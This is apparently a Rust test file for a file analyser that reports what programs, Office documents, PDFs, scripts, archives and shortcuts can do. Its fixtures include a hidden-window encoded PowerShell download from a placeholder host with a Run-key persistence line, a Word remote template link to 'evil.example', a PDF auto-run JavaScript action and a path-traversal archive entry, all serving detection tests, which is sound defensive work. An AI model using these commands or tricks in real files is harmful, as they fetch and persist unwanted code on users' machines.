use std::{io::{Cursor, Write}, path::Path};

use residue_analyze::{Family, Report, bytes_named, file};
use zip::{ZipWriter, write::SimpleFileOptions};

fn zip(entries: &[(&str, &str)]) -> Vec<u8> {
    let mut writer = ZipWriter::new(Cursor::new(Vec::new()));
    for (name, text) in entries {
        writer.start_file(*name, SimpleFileOptions::default()).unwrap();
        writer.write_all(text.as_bytes()).unwrap();
    }
    writer.finish().unwrap().into_inner()
}

fn can(report: &Report, title: &str) -> bool {
    report.abilities.iter().any(|ability| ability.title == title)
}

fn fact<'a>(report: &'a Report, name: &str) -> Option<&'a str> {
    report.facts.iter().find(|fact| fact.name == name).map(|fact| fact.value.as_str())
}

#[test]
fn a_program_of_windows_is_understood() {
    let report = file(Path::new(r"C:\Windows\System32\curl.exe")).unwrap();
    assert_eq!((report.family, report.kind.as_str()), (Family::Program, "Command line program, 64-bit"));
    assert!(can(&report, "Use the internet"), "{:?}", report.abilities);
    assert!(fact(&report, "Description").is_some_and(|text| text.to_lowercase().contains("curl")), "{:?}", report.facts);
    assert!(fact(&report, "Libraries").is_some_and(|text| text.contains("kernel32.dll") || text.contains("api-ms")));
    assert_eq!(report.sha256.len(), 64);
    let library = file(Path::new(r"C:\Windows\System32\version.dll")).unwrap();
    assert_eq!(library.kind, "Windows library, 64-bit");
}

#[test]
fn text_in_both_spellings_is_found_and_versions_are_not_addresses() {
    let wide: Vec<u8> = r"https://wide.example/path HKCU\Software\Fern Notes\Settings".encode_utf16().flat_map(u16::to_le_bytes).collect();
    let mut bytes = b"\x01\x02 see http://plain.example/a?b=1. or 203.0.113.7 but not 6.0.0.0 and 10.0.0.0 \0C:\\ProgramData\\Fern\\log.txt\0http://ocsp.example.com/x\0".to_vec();
    bytes.push(7);
    bytes.extend(&wide);
    let mentions = bytes_named(&bytes, "x.bin").mentions;
    assert_eq!(mentions.urls, ["http://plain.example/a?b=1", "https://wide.example/path", "http://ocsp.example.com/x"], "what every program has comes last");
    assert_eq!(mentions.addresses, ["203.0.113.7"]);
    assert_eq!(mentions.keys, [r"HKCU\Software\Fern Notes\Settings"]);
    assert_eq!(mentions.paths, [r"C:\ProgramData\Fern\log.txt"]);
}

#[test]
fn the_content_decides_and_not_the_name() {
    let program = std::fs::read(r"C:\Windows\System32\version.dll").unwrap();
    let report = bytes_named(&program, "holiday.jpg");
    assert_eq!(report.family, Family::Program);
    assert_eq!(fact(&report, "Name"), Some("Ends with .jpg, but it is a program"));
    assert_eq!(bytes_named(b"\x89PNG\r\n\x1a\n....", "x.exe").kind, "PNG picture");
    assert_eq!(bytes_named(b"", "x").kind, "Empty file");
    assert_eq!(bytes_named(b"hello there", "x.txt").kind, "Text");
}

#[test]
fn documents_say_what_they_can_run_and_where_they_lead() {
    let word = zip(&[("[Content_Types].xml", "<x/>"), ("word/document.xml", "<x/>"), ("word/vbaProject.bin", "x"),
        ("word/_rels/document.xml.rels", r#"<Relationship Target="https://evil.example/t.dotm" TargetMode="External"/><Relationship Target="styles.xml"/>"#)]);
    let report = bytes_named(&word, "letter.docx");
    assert_eq!(report.kind, "Word document");
    assert!(can(&report, "Run macros"));
    assert_eq!(report.abilities.iter().find(|ability| ability.title == "Lead to other places").unwrap().because, ["https://evil.example/t.dotm"]);
    let pdf = bytes_named(b"%PDF-1.7\n1 0 obj << /OpenAction << /S /JavaScript /JS (x) >> >> endobj", "a.pdf");
    assert!(can(&pdf, "Run JavaScript") && can(&pdf, "Do something when opened") && !can(&pdf, "Start programs"));
}

#[test]
fn scripts_show_their_abilities() {
    let report = bytes_named(b"powershell -w hidden -enc SQBFAFgA\niwr https://x.example/a.exe -OutFile a.exe\nreg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v a", "setup.ps1");
    for title in ["Download from the internet", "Change the registry", "Start with Windows", "Hide its window", "Hide what it does"] {
        assert!(can(&report, title), "{title}: {:?}", report.abilities);
    }
    assert!(!can(&bytes_named(b"Write-Output 'hello'", "a.ps1"), "Delete files"));
    let wide: Vec<u8> = [0xff, 0xfe].into_iter().chain("Remove-Item x".encode_utf16().flat_map(u16::to_le_bytes)).collect();
    assert!(can(&bytes_named(&wide, "a.ps1"), "Delete files"));
}

#[test]
fn archives_are_listed_and_never_unpacked() {
    let report = bytes_named(&zip(&[("a.txt", "1"), ("dir/run.exe", "22"), ("../../up.bat", "3")]), "a.zip");
    assert_eq!(report.contents.len(), 3);
    assert_eq!(fact(&report, "Programs and scripts inside"), Some("2"));
}

#[test]
fn a_shortcut_shows_what_it_opens() {
    let mut bytes = vec![0x4c, 0, 0, 0, 1, 0x14, 2, 0];
    bytes.resize(0x4c, 0);
    bytes[0x14] = 32 | 0x80;
    let arguments = "/c calc ".repeat(40);
    bytes.extend((arguments.len() as u16).to_le_bytes());
    bytes.extend(arguments.encode_utf16().flat_map(u16::to_le_bytes));
    let report = bytes_named(&bytes, "x.lnk");
    assert!(fact(&report, "Arguments").unwrap().starts_with("/c calc"));
    assert!(fact(&report, "Long arguments").is_some());
}

/// Broken files are the normal case for an analyser. It must answer, quickly and without falling over.
#[test]
fn damaged_files_never_stop_it() {
    let mut samples = vec![
        ("a.exe", std::fs::read(r"C:\Windows\System32\version.dll").unwrap()), ("a.docx", zip(&[("[Content_Types].xml", "x"), ("word/a", "y")])),
        ("a.pdf", b"%PDF-1.4 /JS /Launch".to_vec()), ("a.lnk", { let mut bytes = vec![0x4c, 0, 0, 0, 1, 0x14, 2, 0]; bytes.resize(200, 0xff); bytes }),
        ("a.msi", { let mut bytes = vec![0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1]; bytes.resize(4096, 3); bytes }),
    ];
    let mut seed = 7u32;
    let mut random = move || { seed ^= seed << 13; seed ^= seed >> 17; seed ^= seed << 5; seed as usize };
    for (name, bytes) in &mut samples {
        for cut in [0, 1, 2, 7, 60, 64, 100, 200, 500, 1000] {
            bytes_named(&bytes[..cut.min(bytes.len())], name);
        }
        for _ in 0..60 {
            let mut broken = bytes.clone();
            for _ in 0..8 {
                let at = random() % broken.len().min(2048);
                broken[at] = random() as u8;
            }
            bytes_named(&broken, name);
        }
    }
}

#[test]
fn every_mention_is_found_once_across_the_seams_of_a_large_file() {
    // Larger than one part, with an address right across the seam, as plain and as wide text.
    let mut bytes = vec![0u8; 20 * 1024 * 1024];
    let mut put = |at: usize, text: &[u8]| bytes[at..at + text.len()].copy_from_slice(text);
    let wide = |text: &str| text.encode_utf16().flat_map(u16::to_le_bytes).collect::<Vec<u8>>();
    let part = 8 * 1024 * 1024;
    put(part - 10, b"https://seam.example/plain/one");
    put(2 * part + 64 * 1024 - 21, &wide("https://seam.example/wide/two"));
    for number in 0..3000 {
        put(1000 + number * 60, format!("https://many.example/{number:05}").as_bytes());
    }
    let report = residue_analyze::bytes_named(&bytes, "large.bin");
    assert_eq!(report.mentions.urls.len(), 3002, "{:?}", report.mentions.urls.iter().filter(|url| !url.contains("many")).collect::<Vec<_>>());
    assert!(report.mentions.urls.contains(&"https://seam.example/plain/one".into()) && report.mentions.urls.contains(&"https://seam.example/wide/two".into()));
    assert_eq!(report.gaps, Vec::<String>::new());
}
